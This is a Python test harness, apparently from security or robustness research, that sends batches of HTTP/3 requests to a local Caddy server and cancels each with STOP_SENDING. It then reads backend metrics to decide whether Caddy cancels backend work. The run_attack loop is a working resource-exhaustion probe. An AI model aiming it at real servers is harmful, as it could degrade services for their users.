#!/usr/bin/env python3
"""
Decisive H1/H5 test.

Backend: Go, 2-second sleep that respects context.Done().
If Caddy propagates STOP_SENDING → context cancel → TCP close:
  → Go backend goroutine exits in ~20ms (H5 confirmed)
  → peak active stays LOW (< THREADS * BATCH * 2s * rate ≈ 300)
  → cancelled counter grows

If Caddy does NOT propagate:
  → goroutines run full 2 seconds
  → peak active grows to THREADS * BATCH * rate * 2s ≈ 300
  → cancelled stays 0
"""
import asyncio, ssl, time, json, threading, urllib.request

HOST = "localhost"
PORT = 9443
METRICS_URL = "http://localhost:28080/metrics"
DURATION = 20  # seconds
THREADS = 2
STREAMS = 1000
BATCH = 4

try:
    from aioquic.asyncio import connect
    from aioquic.asyncio.protocol import QuicConnectionProtocol
    from aioquic.h3.connection import H3Connection
    from aioquic.h3.events import HeadersReceived, DataReceived
    from aioquic.quic.configuration import QuicConfiguration
except ImportError:
    print("aioquic not available")
    raise

metrics_samples = []
metrics_lock = threading.Lock()

def poll_metrics(stop_event):
    while not stop_event.is_set():
        try:
            resp = urllib.request.urlopen(METRICS_URL, timeout=1)
            data = json.loads(resp.read())
            with metrics_lock:
                metrics_samples.append(data)
        except Exception:
            pass
        time.sleep(0.1)

class StopSendingProtocol(QuicConnectionProtocol):
    def quic_event_received(self, event): pass

async def run_attack(thread_id):
    ssl_ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ssl_ctx.check_hostname = False
    ssl_ctx.verify_mode = ssl.CERT_NONE

    import ssl as ssl_mod
    config = QuicConfiguration(is_client=True, verify_mode=ssl_mod.CERT_NONE, alpn_protocols=["h3"])

    start = time.time()
    total = 0

    async with connect(HOST, PORT, configuration=config,
                       create_protocol=StopSendingProtocol) as proto:
        h3 = H3Connection(proto._quic)
        for _ in range(STREAMS):
            if time.time() - start >= DURATION:
                break
            pending = []
            for _ in range(BATCH):
                try:
                    sid = proto._quic.get_next_available_stream_id()
                except Exception:
                    break
                h3.send_headers(stream_id=sid,
                                headers=[(b':method', b'GET'), (b':path', b'/'),
                                         (b':scheme', b'https'),
                                         (b':authority', HOST.encode())],
                                end_stream=True)
                pending.append(sid)
            if not pending:
                await asyncio.sleep(0)
                continue
            proto.transmit()
            await asyncio.sleep(0.020)
            for psid in pending:
                try:
                    proto._quic.stop_stream(psid, error_code=0)
                    total += 1
                except ValueError:
                    pass
            proto.transmit()
            await asyncio.sleep(0)

    return total

def run_thread(thread_id, results):
    loop = asyncio.new_event_loop()
    try:
        n = loop.run_until_complete(run_attack(thread_id))
        results[thread_id] = n
    except Exception as e:
        print(f"Thread {thread_id} error: {e}")
        results[thread_id] = 0
    finally:
        loop.close()

if __name__ == "__main__":
    # Reset backend counters
    try:
        urllib.request.urlopen("http://localhost:28080/reset", timeout=2)
    except Exception:
        pass

    stop_ev = threading.Event()
    poll_thread = threading.Thread(target=poll_metrics, args=(stop_ev,), daemon=True)
    poll_thread.start()

    results = {}
    threads = []
    t0 = time.time()
    for i in range(THREADS):
        t = threading.Thread(target=run_thread, args=(i, results))
        threads.append(t)
        t.start()

    for t in threads:
        t.join()

    stop_ev.set()
    elapsed = time.time() - t0

    total_sent = sum(results.values())

    with metrics_lock:
        samples = list(metrics_samples)

    final = {}
    try:
        resp = urllib.request.urlopen(METRICS_URL, timeout=2)
        final = json.loads(resp.read())
    except Exception:
        pass

    if samples:
        peak_active = max(s["active"] for s in samples)
        avg_active = sum(s["active"] for s in samples) / len(samples)
    else:
        peak_active = final.get("peak", 0)
        avg_active = 0

    rate = total_sent / elapsed if elapsed > 0 else 0
    little_h5 = rate * 0.020  # expected if goroutines die in 20ms (H5)
    little_h1 = rate * 2.0    # expected if goroutines run full 2s (H1)

    print(f"\n=== DECISIVE TEST RESULTS ===")
    print(f"Duration:          {elapsed:.1f}s")
    print(f"STOP_SENDING sent: {total_sent}")
    print(f"Rate:              {rate:.1f}/s")
    print(f"Backend peak:      {peak_active}")
    print(f"Backend avg:       {avg_active:.1f}")
    print(f"Backend cancelled: {final.get('cancelled', '?')}")
    print(f"Backend completed: {final.get('completed', '?')}")
    print(f"")
    print(f"H5 prediction (Caddy cancels, 20ms goroutine life): {little_h5:.1f} concurrent")
    print(f"H1 prediction (no cancel, 2s goroutine life):       {little_h1:.1f} concurrent")
    print(f"")
    if peak_active < little_h5 * 3:
        verdict = "H5 CONFIRMED: Caddy correctly propagates STOP_SENDING → context cancel"
    elif peak_active > little_h5 * 10:
        verdict = "H1 CONFIRMED: Caddy does NOT cancel backend goroutines on STOP_SENDING"
    else:
        verdict = "INCONCLUSIVE: peak between H5 and H1 predictions"
    print(f"VERDICT: {verdict}")
